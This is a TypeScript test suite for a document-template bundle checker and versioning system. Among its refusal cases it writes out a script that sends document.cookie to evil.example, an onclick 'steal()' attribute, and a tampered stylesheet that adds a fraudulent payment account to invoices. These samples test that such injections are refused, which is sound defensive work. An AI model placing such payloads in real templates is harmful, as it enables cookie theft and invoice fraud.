// A company's own document templates (src/core/documents/bundle.ts, bundle-check.ts and
// src/documents/kit/upload.ts): every refusal the check makes names the file (and line), a name
// missing on a list's item is caught even where Mustache would print an outer value, an active
// bundle that can't be drawn falls back to Standard, versions share their files, a kit downloaded,
// changed and uploaded draws with the change, and the sample data's version is small and valid.
//
// Run with `npm run test:documents` (bundled by scripts/agent-test.mjs).
import fs from 'node:fs';
import path from 'node:path';
import { createHash, randomBytes } from 'node:crypto';
import { seed, readyDb } from '../src/seed';
import { PLUGIN_BASES } from '../src/plugins/bases';
import { diffRecords, adminOnly, type AnyDb } from '../src/records';
import { describeChange } from '../src/core/history/describe';
import { sha256 } from '../src/core/documents/sha256';
import { activateBundle, activeBundle, activeBundleState, addBundleVersion, bundleOf, bundleVersionId, storedFileId, resetBundle, rollBackTarget, STANDARD_FONT_FILES, whyNotActivate, type BundleProblem } from '../src/core/documents/bundle';
import { MAX_BUNDLE_FILE, type BundleInput } from '../src/core/documents/bundle-check';
import { checkBundle } from '../src/core/documents/check';
import { dataSources } from '../src/core/documents/data';
import { SAMPLE_LOOK } from '../src/core/documents/sample';
import { documentBundlesArea } from '../src/core/documents/area';
import { renderDocument, DOCUMENT_POLICY, documentPolicy } from '../src/documents/render';
import { STANDARD } from '../src/documents/standard';
import { inlineBundle, dataUrl, hashBytes, storedDataUrl } from '../src/documents/inline';
import { STANDARD_FONTS } from '../src/documents/server/fonts';
import { kitZip } from '../src/documents/kit';
import { bundleFiles as kitText, fontFiles, KIT } from '../src/documents/kit/layout';
import { allSamples } from '../src/documents/kit/samples';
import { packZip, unpackZip } from '../src/documents/kit/zip';
import { bundleFilesOf, readKitZip } from '../src/documents/kit/upload';
import type { Db } from '../src/data';

import { editVersion, libraryFiles, withIntroduction, introduction, withHeading, headingOf } from '../src/plugins/documents/library';

let failed = 0;
function check(what: string, ok: unknown, detail: unknown = '') {
  if (!ok) failed++;
  console.log(`${ok ? '✓' : '✗'} ${what}${!ok && detail ? `: ${typeof detail === 'string' ? detail : JSON.stringify(detail)}` : ''}`);
}
const kb = (n: number) => `${(n / 1024).toFixed(1)} kB`;
const show = (ps: BundleProblem[]) => ps.map((p) => `${p.path}${p.line ? `:${p.line}` : ''} ${p.what}`).join(' | ');

// ---- SHA-256, as Node's ----
{
  const sizes = [0, 1, 55, 56, 63, 64, 65, 1000, 1024 * 1024 + 7];
  const bad = sizes.filter((n) => { const b = new Uint8Array(randomBytes(n)); return sha256(b) !== createHash('sha256').update(b).digest('hex'); });
  check(`sha256 equals Node's on ${sizes.length} sizes (0 bytes to 1 MB), and text hashes as UTF-8`, !bad.length && sha256('é ✓') === createHash('sha256').update('é ✓').digest('hex'), `sizes ${bad.join(', ')}`);
  const big = new Uint8Array(randomBytes(10 * 1024 * 1024));
  const t = performance.now();
  sha256(big);
  console.log(`  hashing 10 MB took ${Math.round(performance.now() - t)} ms`);
}

// ---- Standard's Inter, known by hash ----
const INTER_DIR = path.join(process.cwd(), 'node_modules/@fontsource-variable/inter/files');
const fonts = Object.fromEntries(fontFiles(STANDARD).map((f) => [f, new Uint8Array(fs.readFileSync(path.join(INTER_DIR, f)))]));
{
  const known = Object.fromEntries(Object.entries(STANDARD_FONT_FILES).map(([id, f]) => [f.name, { id, size: f.size }]));
  const off = Object.entries(fonts).filter(([name, bytes]) => known[name]?.id !== createHash('sha256').update(bytes).digest('hex') || known[name]?.size !== bytes.length);
  check(`Standard's ${Object.keys(fonts).length} Inter files are known by their hash and size (STANDARD_FONT_FILES)`, Object.keys(fonts).length === 7 && Object.keys(known).length === 7 && !off.length, off.map(([n]) => n).join(', '));
}

// ---- The kit of Standard, as a bundle's files ----
const standardKit = (): Record<string, string | Uint8Array> => ({ ...kitText(STANDARD), ...Object.fromEntries(Object.entries(fonts).map(([n, b]) => [`${KIT.assets}${n}`, b])) });
const asInput = (files: Record<string, string | Uint8Array | { size: number }>): BundleInput => Object.fromEntries(Object.entries(files).map(([p, c]) => [p, c instanceof Uint8Array ? { size: c.length } : c]));
const LAYOUT = `${KIT.templates}${KIT.layout}.mustache`;
const CELL = `${KIT.templates}cell.mustache`;
{
  const problems = checkBundle(asInput(standardKit()));
  check("Standard's own kit passes the check with no problems at all", !problems.length, show(problems));
}

// ---- Each refusal names the file (and line) ----
const withLayout = (edit: (t: string) => string, extra: Record<string, string | Uint8Array | { size: number }> = {}) => {
  const files: Record<string, string | Uint8Array | { size: number }> = { ...standardKit(), ...extra };
  files[LAYOUT] = edit(files[LAYOUT] as string);
  return asInput(files);
};
const lineOf = (text: string, needle: string) => text.slice(0, text.indexOf(needle)).split('\n').length;
const refusals: { what: string; files: BundleInput; path: string; line?: number; says: RegExp }[] = [];
const refuse = (what: string, files: BundleInput, path: string, says: RegExp, needle?: string) =>
  refusals.push({ what, files, path, says, line: needle ? lineOf(files[path] as string, needle) : undefined });
const at3 = (t: string, add: string) => t.replace('<header class="bd-head">', `${add}\n<header class="bd-head">`);
{
  const noLayout = asInput(standardKit());
  delete noLayout[LAYOUT];
  refuse('a missing layout (documents/document.mustache)', noLayout, LAYOUT, /missing/);
  const noCss = asInput(standardKit());
  delete noCss[KIT.css];
  refuse('a missing stylesheet (theme/style.css)', noCss, KIT.css, /missing/);
  refuse('an unknown field', withLayout((t) => at3(t, '<p>{{company.nmae}}</p>')), LAYOUT, /has no field nmae/, '{{company.nmae}}');
  refuse('an unknown field at the top', withLayout((t) => at3(t, '<p>{{subtotaI}}</p>')), LAYOUT, /isn't a field/, '{{subtotaI}}');
  refuse('an unknown block', withLayout((t) => at3(t, '{{> payment_schdule}}')), LAYOUT, /no documents\/payment_schdule\.mustache/, '{{> payment_schdule}}');
  for (const tag of ['script', 'iframe', 'form', 'meta', 'base', 'link']) {
    const html = tag === 'meta' ? '<meta http-equiv="refresh" content="0">' : tag === 'base' ? '<base href="x/">' : tag === 'link' ? '<link rel="stylesheet" href="x.css">' : `<${tag}></${tag}>`;
    refuse(`<${tag}>`, withLayout((t) => at3(t, html)), LAYOUT, new RegExp(`<${tag}>`), html);
  }
  refuse('an <svg><script> inside', withLayout((t) => at3(t, '<svg><SCRIPT>x()</SCRIPT></svg>')), LAYOUT, /<script>/, '<svg>');
  refuse('an on… attribute', withLayout((t) => at3(t, '<div class="x" onclick="steal()">x</div>')), LAYOUT, /onclick attribute/, 'onclick');
  refuse('an on… attribute in a partial', asInput({ ...standardKit(), [CELL]: '<td onmouseover="x">{{#text}}{{value}}{{/text}}</td>\n' }), CELL, /onmouseover/, 'onmouseover');
  refuse('an image from a web address', withLayout((t) => at3(t, '<img alt="logo" src="https://cdn.example.com/logo.png">')), LAYOUT, /isn't a file in the bundle/, '<img');
  refuse('a link out', withLayout((t) => at3(t, '<a href="https://example.com">site</a>')), LAYOUT, /links to https:\/\/example\.com/, '<a href');
  refuse('an address from a field', withLayout((t) => at3(t, '<img alt="" src="{{company.name}}.png">')), LAYOUT, /from a field/, '<img');
  refuse('an image that isn\'t in the bundle', withLayout((t) => at3(t, '<img alt="" src="../theme/assets/logo.png">')), LAYOUT, /looked for theme\/assets\/logo\.png/, '<img');
  refuse('a stylesheet loading a web font', asInput({ ...standardKit(), [KIT.css]: `${kitText(STANDARD)[KIT.css]}\n@font-face { font-family: X; src: url(https://fonts.example.com/x.woff2); }\n` }), KIT.css, /loads https:\/\/fonts\.example\.com/, 'https://fonts');
  refuse('a stylesheet using a missing image', asInput({ ...standardKit(), [KIT.css]: `${kitText(STANDARD)[KIT.css]}\n.bd-head { background: url(assets/missing.png); }\n` }), KIT.css, /missing\.png/, 'missing.png');
  refuse('@import', asInput({ ...standardKit(), [KIT.css]: `@import url(other.css);\n${kitText(STANDARD)[KIT.css]}` }), KIT.css, /@import/, '@import');
  refuse('a file over 2 MB', asInput({ ...standardKit(), 'theme/assets/photo.jpg': { size: MAX_BUNDLE_FILE + 1 } }), 'theme/assets/photo.jpg', /at most 2 MB/);
  const many = Object.fromEntries(Array.from({ length: 6 }, (_, i) => [`theme/assets/big-${i}.png`, { size: MAX_BUNDLE_FILE - 1 }]));
  refuse('a bundle over 10 MB', asInput({ ...standardKit(), ...many }), '', /at most 10 MB/);
  refuse('unescaped output', withLayout((t) => at3(t, '<p>{{{notes}}}</p>')), LAYOUT, /unescaped/, '{{{notes}}}');
  refuse('a field inside <style>', withLayout((t) => at3(t, '<style>.x { color: {{company.name}} }</style>')), LAYOUT, /inside <style>/, '<style>');
  refuse("a tag's name from a field", withLayout((t) => at3(t, '<{{type}}>x</{{type}}>')), LAYOUT, /tag whose name/, '<{{type}}>');
  refuse('a tag split by a section', withLayout((t) => at3(t, '<scr{{#keep}}X{{/keep}}ipt>')), LAYOUT, /tag whose name/, '<scr');
  refuse('a template that ends inside a tag', asInput({ ...standardKit(), [CELL]: '<td class="x" \n' }), CELL, /ends inside a tag/);
  refuse('a broken template', withLayout((t) => at3(t, '{{#meta}}<p>')), LAYOUT, /Unclosed section/);
}
for (const r of refusals) {
  const problems = checkBundle(r.files);
  const hit = problems.find((p) => p.stops && p.path === r.path && r.says.test(p.what) && (r.line === undefined || p.line === r.line));
  check(`refused: ${r.what}, naming ${r.path || 'the bundle'}${r.line ? ` line ${r.line}` : ''}`, hit, show(problems));
}

// ---- Mustache's trap: a name missing on a list's item ----
{
  const problems = checkBundle(withLayout((t) => at3(t, '<table>{{#meta}}<tr><td>{{name}}</td></tr>{{/meta}}</table>')));
  const hit = problems.find((p) => p.stops && /isn't a field of each item of \{\{#meta\}\}/.test(p.what) && /outer name/.test(p.what));
  check('a field missing on a row is reported even when an outer field has the same name ({{#meta}}{{name}}{{/meta}}, with name at the top)', hit, show(problems));
  const fine = checkBundle(withLayout((t) => at3(t, '{{#totals}}{{#payment}}{{label}}{{/payment}}{{/totals}}{{#company}}{{kind}}{{/company}}{{#note.length}}x{{/note.length}}')));
  check("but a group opened inside a row still reads the row's fields ({{#payment}}{{label}}), as Standard's totals do", !fine.some((p) => p.stops && /payment|kind/.test(p.what)), show(fine));
}

// ---- A sample data and its one version ----
const db = seed();
const trunkSize = JSON.stringify({ ...db, documentBundles: [], bundleFiles: [] }).length;
const sampleBytes = JSON.stringify(db).length - trunkSize;
check(`the sample data has one version of document templates, not active (${db.documentBundles.length} version, ${db.bundleFiles.length} file records)`, db.documentBundles.length === 1 && !db.documentBundle && db.bundleFiles.length === 3);
check(`the sample version grows the sample data by ${kb(sampleBytes)}, under 60 kB`, sampleBytes < 60 * 1024);
check('the sample version can be drawn, with no problems', !whyNotActivate(db, db.documentBundles[0].id) && !checkBundle(asInput(Object.fromEntries(Object.entries(db.documentBundles[0].files).map(([p, id]) => [p, db.bundleFiles.find((f) => f.id === id)?.text ?? { size: STANDARD_FONT_FILES[id]?.size ?? 0 }])))).length);
check("a company's own data gets no sample version", readyDb({ companyName: 'Own Co.', team: [{ id: 't-own', name: 'Own', initials: 'O', color: '#000' }] }).documentBundles.length === 0);
const invoice = db.invoices[0];
const kinds = PLUGIN_BASES.flatMap((p) => p.documentKinds ?? []);
const invoiceKind = kinds.find((k) => k.id === 'invoice')!;
const model = invoiceKind.build(db, invoice as never);

// ---- Activation, roll back, reset, and what history says ----
{
  const sample = db.documentBundles[0];
  check('with no version active, documents draw with Standard', activeBundle(db) === STANDARD && renderDocument(model, activeBundle(db)) === renderDocument(model));
  const on = activateBundle(db, sample.id);
  const drawn = renderDocument(model, activeBundle(on));
  check('activating the sample version draws documents with it: its look is in the page, its policy allows data: images and fonts', drawn.includes('#1d4f91') && drawn.includes(SAMPLE_LOOK.trim().split('\n')[1]) && drawn.includes("img-src data:") && activeBundle(on).version?.number === 1);
  check("Standard's page and policy are unchanged", DOCUMENT_POLICY === "default-src 'none'; style-src 'unsafe-inline'; font-src data:; base-uri 'none'; form-action 'none'" && documentPolicy('data:', true) === "default-src 'none'; style-src 'unsafe-inline'; font-src data:; img-src data:; base-uri 'none'; form-action 'none'" && documentPolicy('https://app/fonts/', true).includes('font-src https://app/fonts/ data:;'));
  const changes = diffRecords(db as unknown as AnyDb, on as unknown as AnyDb, new Map(), 't');
  check(`activating is one admin-only row ($meta / documentBundle), and history says "${describeChange(db as unknown as AnyDb, on as unknown as AnyDb, changes)}"`, changes.upserts.length === 1 && adminOnly(changes.upserts[0]) && describeChange(db as unknown as AnyDb, on as unknown as AnyDb, changes) === 'Activated document templates version 1');
  const off = resetBundle(on);
  const back = diffRecords(on as unknown as AnyDb, off as unknown as AnyDb, new Map(), 't');
  check(`Reset to Standard deletes that row, and history says "${describeChange(on as unknown as AnyDb, off as unknown as AnyDb, back)}"`, !('documentBundle' in off) && back.deletes.length === 1 && adminOnly(back.deletes[0]) && activeBundle(off) === STANDARD && describeChange(on as unknown as AnyDb, off as unknown as AnyDb, back) === 'Went back to the Standard document templates');
  const plain = { ...on } as Db;
  const generic = describeChange(db as unknown as AnyDb, plain as unknown as AnyDb, changes);
  check(`described without the screen's words too (an agent or undo): "${generic}"`, generic === 'Activated document templates version 1');
}

// ---- An active bundle that can't be drawn falls back to Standard and says why ----
{
  const sample = db.documentBundles[0];
  const layoutId = sample.files[LAYOUT];
  const broken = { ...db, documentBundle: sample.id, bundleFiles: db.bundleFiles.map((f) => (f.id === layoutId ? { ...f, text: `${f.text}{{#meta}}` } : f)) };
  const state = activeBundleState(broken);
  check(`an active bundle with a broken template draws Standard and reports the problem ("${state.problems[0] ? `${state.problems[0].path}: ${state.problems[0].what}` : ''}")`, state.bundle === STANDARD && state.version?.id === sample.id && state.problems[0]?.path === LAYOUT && state.problems[0].stops);
  const lost = { ...db, documentBundle: sample.id, bundleFiles: db.bundleFiles.filter((f) => f.id !== layoutId) };
  check("so does one whose file isn't in the data, naming the file", activeBundleState(lost).bundle === STANDARD && activeBundleState(lost).problems[0]?.path === LAYOUT);
  check('such a version cannot be activated', /can't be used/.test(whyNotActivate(broken, sample.id)));
  const gone = activeBundleState({ ...db, documentBundle: sample.id, documentBundles: [] });
  check(`deleting the active version's record falls back to Standard with the banner's reason ("${gone.problems[0]?.what}")`, gone.bundle === STANDARD && gone.problems[0]?.stops && /isn't in the data/.test(gone.problems[0].what));
}

// ---- Activating pins content: a member can't change what an active version draws ----
{
  const sample = db.documentBundles[0];
  const on = activateBundle(db, sample.id);
  check(`a version's id is the hash of its files map (${sample.id.slice(0, 12)}…), and the untouched active version draws (control)`, sample.id === bundleVersionId(sample.files) && activeBundle(on).version?.id === sample.id && !activeBundleState(on).problems.length);
  // (a) the active version's files map edited in place: the stylesheet pointed at another, valid file
  const evilCss = `${db.bundleFiles.find((f) => f.id === sample.files[KIT.css])!.text}\n.bd-company::after { content: " pay to account 666"; }\n`;
  const evil = { id: sha256(evilCss), text: evilCss };
  const remapped = { ...on, bundleFiles: [...on.bundleFiles, evil], documentBundles: on.documentBundles.map((v) => (v.id === sample.id ? { ...v, files: { ...v.files, [KIT.css]: evil.id } } : v)) };
  const a = activeBundleState(remapped);
  check(`the active version's files map edited in place draws Standard and says why ("${a.problems[0]?.what}")`, a.bundle === STANDARD && a.problems[0]?.stops && /list of files has changed/.test(a.problems[0].what) && !renderDocument(model, a.bundle).includes('666'));
  // (b) a text file record the active version uses rewritten, keeping its id
  const rewritten = { ...on, bundleFiles: on.bundleFiles.map((f) => (f.id === sample.files[KIT.css] ? { ...f, text: evilCss } : f)) };
  const b = activeBundleState(rewritten);
  check(`an active version's text file rewritten under the same id draws Standard, naming the file ("${b.problems[0]?.path}: ${b.problems[0]?.what}")`, b.bundle === STANDARD && b.problems[0]?.path === KIT.css && /has changed since this version was made/.test(b.problems[0].what));
  // (c) a stored file record pointed at other bytes in the bucket
  const logoBytes = new Uint8Array(randomBytes(4096));
  const logoId = sha256(logoBytes);
  const file = { fileId: storedFileId(logoId), name: 'theme/assets/logo.png', type: 'image/png', size: logoBytes.length, uploaded: '2026-11-29T12:00:00Z' };
  const withLogo = addBundleVersion(db, { ...Object.fromEntries(Object.entries(sample.files).map(([p, id]) => [p, { id, text: db.bundleFiles.find((f) => f.id === id)?.text }])), 'theme/assets/logo.png': { id: logoId, file } }, { note: 'logo', createdBy: 'u1', created: '2026-11-29T12:00:00Z', problems: [] });
  const logoOn = activateBundle(withLogo.db, withLogo.version.id);
  const repointed = { ...logoOn, bundleFiles: logoOn.bundleFiles.map((f) => (f.id === logoId ? { ...f, file: { ...f.file!, fileId: 'bundle-someone-elses' } } : f)) };
  check('a stored file record pointed at other bytes draws Standard, naming the file', activeBundleState(repointed).bundle === STANDARD && activeBundleState(repointed).problems[0]?.path === 'theme/assets/logo.png');
  // (d) the bytes themselves replaced, as whoever draws reads them (browser and server share storedDataUrl)
  const key = `stored/${logoId}`;
  const good = await storedDataUrl(key, file, logoBytes).then((u) => u.startsWith('data:image/png;base64,'), () => false);
  const swapped = await storedDataUrl(key, file, new Uint8Array(randomBytes(4096))).then(() => '', (e: Error) => e.message);
  check(`a stored file's bytes are written in only when they hash to its id; others are refused ("${swapped}")`, good && /theme\/assets\/logo\.png has changed since this version was made/.test(swapped));
  const big = new Uint8Array(randomBytes(1024 * 1024));
  const t = performance.now();
  const h = await hashBytes(big);
  check(`hashBytes (Web Crypto) equals Node's sha256, and hashes 1 MB in ${(performance.now() - t).toFixed(1)} ms`, h === createHash('sha256').update(big).digest('hex'));
  // the same content uploaded again is the same version
  const again = addBundleVersion(on, Object.fromEntries(Object.entries(sample.files).map(([p, id]) => [p, { id, text: db.bundleFiles.find((f) => f.id === id)?.text }])), { note: 'again', createdBy: 'u1', created: '2026-11-29T13:00:00Z', problems: [] });
  check('the same files uploaded again are the same version: nothing is added', again.existing && again.version.id === sample.id && again.db === on);
  // the cost: drawing state cached per version and data, hashing once
  const fresh = () => ({ ...on, documentBundles: on.documentBundles.map((v) => ({ ...v })), bundleFiles: [...on.bundleFiles] });
  const cold: number[] = [];
  for (let i = 0; i < 20; i++) { const d = fresh(); const t0 = performance.now(); activeBundleState(d); cold.push(performance.now() - t0); }
  const warmDb = fresh();
  activeBundleState(warmDb);
  const t1 = performance.now();
  for (let i = 0; i < 1000; i++) activeBundleState(warmDb);
  const warm = (performance.now() - t1) / 1000;
  cold.sort((x, y) => x - y);
  console.log(`  activeBundleState on the sample version: ${cold[10].toFixed(2)} ms median when the bundle data changed (hashing and checking), ${(warm * 1000).toFixed(1)} µs when it didn't (cached)`);
  check('drawing state is cached: unchanged data costs under 0.05 ms, changed data under 20 ms', warm < 0.05 && cold[10] < 20);
}

// ---- Download the kit, change it, upload it ----
const zipOf = (files: Record<string, string | Uint8Array>, folder = 'acme-design-build-co-documents') => packZip(Object.fromEntries(Object.entries(files).map(([p, c]) => [`${folder}/${p}`, c])));
{
  const kit = kitZip({ company: db.companyName, kinds, sources: dataSources(PLUGIN_BASES), samples: allSamples(db, kinds), bundle: STANDARD, fonts });
  const files = Object.fromEntries(Object.entries(unpackZip(kit.bytes)).map(([p, b]) => [p.split('/').slice(1).join('/'), b]));
  const css = new TextDecoder().decode(files[KIT.css]);
  check('the kit as downloaded names the company in .bd-company', /\.bd-company\s*\{/.test(css));
  files[KIT.css] = new TextEncoder().encode(`${css}\n.bd-company { color: rgb(200, 30, 120); }\n`);
  const t0 = performance.now();
  const read = readKitZip(zipOf(files));
  const ms = performance.now() - t0;
  check(`the downloaded kit with the company name's colour changed uploads with no problem (checked in ${Math.round(ms)} ms)`, !read.problems.length, show(read.problems));
  check('GUIDE.md, samples/ and preview.html are left out, not stored', !Object.keys(read.files).some((p) => p === KIT.guide || p === KIT.preview || p.startsWith(KIT.samples)) && Object.keys(files).some((p) => p.startsWith(KIT.samples)));
  const { files: kept, uploads } = bundleFilesOf(read.files, new Set(db.bundleFiles.map((f) => f.id)), '2026-11-29T12:00:00Z');
  check("Standard's Inter files aren't stored again: nothing to upload", !uploads.length && Object.entries(kept).filter(([p]) => p.startsWith(KIT.assets)).every(([, f]) => STANDARD_FONT_FILES[f.id] && !f.file));
  const one = addBundleVersion(db, kept, { note: 'Pink name', createdBy: 'u1', created: '2026-11-29T12:00:00Z', problems: read.problems });
  check(`it becomes version ${one.version.number}, adding only the one changed file record (${one.db.bundleFiles.length - db.bundleFiles.length})`, one.version.number === 2 && one.db.bundleFiles.length === db.bundleFiles.length + 1 && one.db.documentBundles.length === 2);
  const page = renderDocument(model, activeBundle(activateBundle(one.db, one.version.id)));
  check('activated, an invoice draws with the new colour', page.includes('rgb(200, 30, 120)'));
  check('two versions that differ in one file share every other file record', Object.entries(one.version.files).filter(([p, id]) => db.documentBundles[0].files[p] !== id).map(([p]) => p).join() === KIT.css);
  // a logo, in the template and in the stylesheet
  const logo = new Uint8Array(randomBytes(900 * 1024)); // stands for a 900 kB image
  const withLogo = { ...files, 'theme/assets/logo.png': logo, [LAYOUT]: new TextEncoder().encode(new TextDecoder().decode(files[LAYOUT]).replace('<div class="bd-company">', '<img class="logo" alt="" src="../theme/assets/logo.png"><div class="bd-company">')) };
  withLogo[KIT.css] = new TextEncoder().encode(`${new TextDecoder().decode(files[KIT.css])}\n.bd-head { background: url("assets/logo.png") no-repeat right top / 1px 1px; }\n`);
  const t1 = performance.now();
  const readLogo = readKitZip(zipOf(withLogo));
  const { files: keptLogo, uploads: up } = bundleFilesOf(readLogo.files, new Set(one.db.bundleFiles.map((f) => f.id)), '2026-11-29T12:00:00Z');
  const two = addBundleVersion(one.db, keptLogo, { note: 'Logo', createdBy: 'u1', created: '2026-11-29T12:05:00Z', problems: readLogo.problems });
  const state = activeBundleState(activateBundle(two.db, two.version.id));
  const inlined = await inlineBundle(state.bundle, (p) => STANDARD_FONTS[p] ?? (state.bundle.stored?.[p] ? dataUrl('image/png', logo) : undefined));
  const drawn = renderDocument(model, inlined.bundle);
  const tookMs = performance.now() - t1;
  check(`a kit with a 900 kB logo checks, keeps and draws in ${Math.round(tookMs)} ms (limit 1 s)`, !readLogo.problems.length && tookMs < 1000, show(readLogo.problems));
  check('the logo is one stored file to upload, kept as a StoredFile and listed in filesInUse', up.length === 1 && up[0].fileId === `bundle-${sha256(logo)}` && two.db.bundleFiles.some((f) => f.file?.fileId === up[0].fileId) && documentBundlesArea.filesInUse!(two.db).includes(up[0].fileId));
  check('drawn, the logo is written into the page as data: in the template and the stylesheet, and nothing else is named', (drawn.match(/data:image\/png;base64,/g) ?? []).length === 2 && !/stored\/[0-9a-f]{64}/.test(drawn) && !/fonts\/inter/.test(drawn));
  check(`Roll back goes from version ${two.version.number} to version ${rollBackTarget(activateBundle(two.db, two.version.id))?.number}`, rollBackTarget(activateBundle(two.db, two.version.id))?.id === one.version.id);
  // a kind's own layout
  const own = { ...files, [`${KIT.templates}invoice.mustache`]: new TextEncoder().encode('<article class="budget-doc"><h1 class="own-invoice">{{name}}</h1></article>\n') };
  const readOwn = readKitZip(zipOf(own));
  const three = addBundleVersion(db, bundleFilesOf(readOwn.files, new Set(), '2026-11-29T13:00:00Z').files, { note: 'Own invoice', createdBy: 'u1', created: '2026-11-29T13:00:00Z', problems: readOwn.problems });
  const ownBundle = activeBundle(activateBundle(three.db, three.version.id));
  const proposal = db.budgets.find((b) => b.status !== undefined)!;
  const proposalModel = kinds.find((k) => k.id === (proposal.kind === 'Change Order' ? 'change-order' : 'proposal'))!.build(db, proposal as never);
  check('a kind with its own layout (documents/invoice.mustache) draws with it; other kinds keep documents/document.mustache', !readOwn.problems.some((p) => p.stops) && renderDocument(model, ownBundle).includes('class="own-invoice"') && !renderDocument(proposalModel, ownBundle).includes('own-invoice'), show(readOwn.problems));
}

// ---- A <script> in an upload: refused, the file named, nothing to keep ----
{
  const files = standardKit();
  files[LAYOUT] = (files[LAYOUT] as string).replace('</article>', '<script>fetch("https://evil.example/" + document.cookie)</script>\n</article>');
  const read = readKitZip(zipOf(files));
  const stop = read.problems.find((p) => p.stops);
  check(`an upload with a <script> is refused, naming ${stop?.path}, line ${stop?.line}`, stop?.path === LAYOUT && /<script>/.test(stop.what) && stop.line === lineOf(files[LAYOUT] as string, '<script>'), show(read.problems));
  // an agent's draft keeps it (src/plugins/documents/bundle-tools.ts), to fix: it can't be activated or drawn
  const draft = addBundleVersion(db, bundleFilesOf(read.files, new Set(), 'x').files, { note: 'Draft', createdBy: '', created: 'x', problems: read.problems });
  const drawn = bundleOf(draft.db, draft.version);
  check(`a draft whose check found a problem that stops is kept, can't be activated ("${whyNotActivate(draft.db, draft.version.id)}") and draws as Standard with that problem`,
    /can't be used: documents\/document\.mustache, line \d+: .*<script>/.test(whyNotActivate(draft.db, draft.version.id)) && drawn.bundle === STANDARD && drawn.problems[0]?.path === LAYOUT && !rollBackTarget(draft.db));
  let threw = false;
  try { activateBundle(draft.db, draft.version.id); } catch { threw = true; }
  check('and activateBundle refuses it', threw);
  // a page problem only the full check finds (an unknown merge field) still stops the draft being drawn
  const page = standardKit();
  page['pages/terms.md'] = 'Dear {{customer.nickname}},\n';
  const readPage = readKitZip(zipOf(page), { offered: [] });
  const pageDraft = addBundleVersion(db, bundleFilesOf(readPage.files, new Set(), 'x').files, { note: 'Page draft', createdBy: '', created: 'x', problems: readPage.problems });
  check(`a stopping problem only the full check finds (${show(readPage.problems.filter((p) => p.stops))}) is kept with the draft, and stops it being drawn`, readPage.problems.some((p) => p.stops) && bundleOf(pageDraft.db, pageDraft.version).problems.length > 0 && whyNotActivate(pageDraft.db, pageDraft.version.id) !== '');
  const big = standardKit();
  big['theme/assets/photo.png'] = new Uint8Array(randomBytes(MAX_BUNDLE_FILE + 1024));
  big[LAYOUT] = (big[LAYOUT] as string).replace('<div class="bd-company">', '<img alt="" src="../theme/assets/photo.png"><div class="bd-company">');
  const tooBig = readKitZip(zipOf(big));
  check(`a zip holding a file over 2 MB is refused once, naming it, and the file isn't unpacked ("${show(tooBig.problems)}")`, tooBig.problems.length === 1 && tooBig.problems[0].path === 'theme/assets/photo.png' && !('theme/assets/photo.png' in tooBig.files));
  const notZip = readKitZip(new TextEncoder().encode('not a zip'));
  check(`a file that isn't a zip is refused: "${notZip.problems[0]?.what}"`, notZip.problems[0]?.stops && !Object.keys(notZip.files).length);
}

{
  const clean = { ...seed(), documentBundles: [], bundleFiles: [], documentBundle: undefined };
  const item = { id: 'proposal', label: 'Proposal', page: false };
  const words = 'Thanks & welcome <test> {{name}}\nNext line';
  const changed = withIntroduction(withHeading(STANDARD.document, 'Estimate'), words);
  check('heading and introduction round trip as literal text', introduction(changed) === words && headingOf(changed) === 'Estimate' && !changed.includes('<test>'));
  const sources = { offered: dataSources(PLUGIN_BASES) };
  const draft = editVersion(clean, libraryFiles(clean), item, changed, sources);
  check('editing Standard keeps the active design intact', !draft.db.documentBundle && !whyNotActivate(draft.db, draft.version.id));
  const active = activateBundle(draft.db, draft.version.id);
  const files = libraryFiles(active, draft.version);
  const letter = { id: 'cover-letter', label: 'Cover letter', page: true };
  const edited = editVersion(active, files, letter, 'Dear {{customer.name}}', sources);
  const bundle = bundleOf(edited.db, edited.version).bundle;
  check('editing a page preserves the proposal override and default invoice', bundle.pages?.written?.['cover-letter'] === 'Dear {{customer.name}}' && bundle.partials.proposal === changed && !bundle.partials.invoice);
  check('invalid merge fields block saving', editVersion(active, files, letter, '{{invalid.unknown}}', sources).version.problems.some(p => p.stops));
}

if (failed) {
  console.log(`\n${failed} failed`);
  process.exit(1);
}
console.log('\nAll passed');
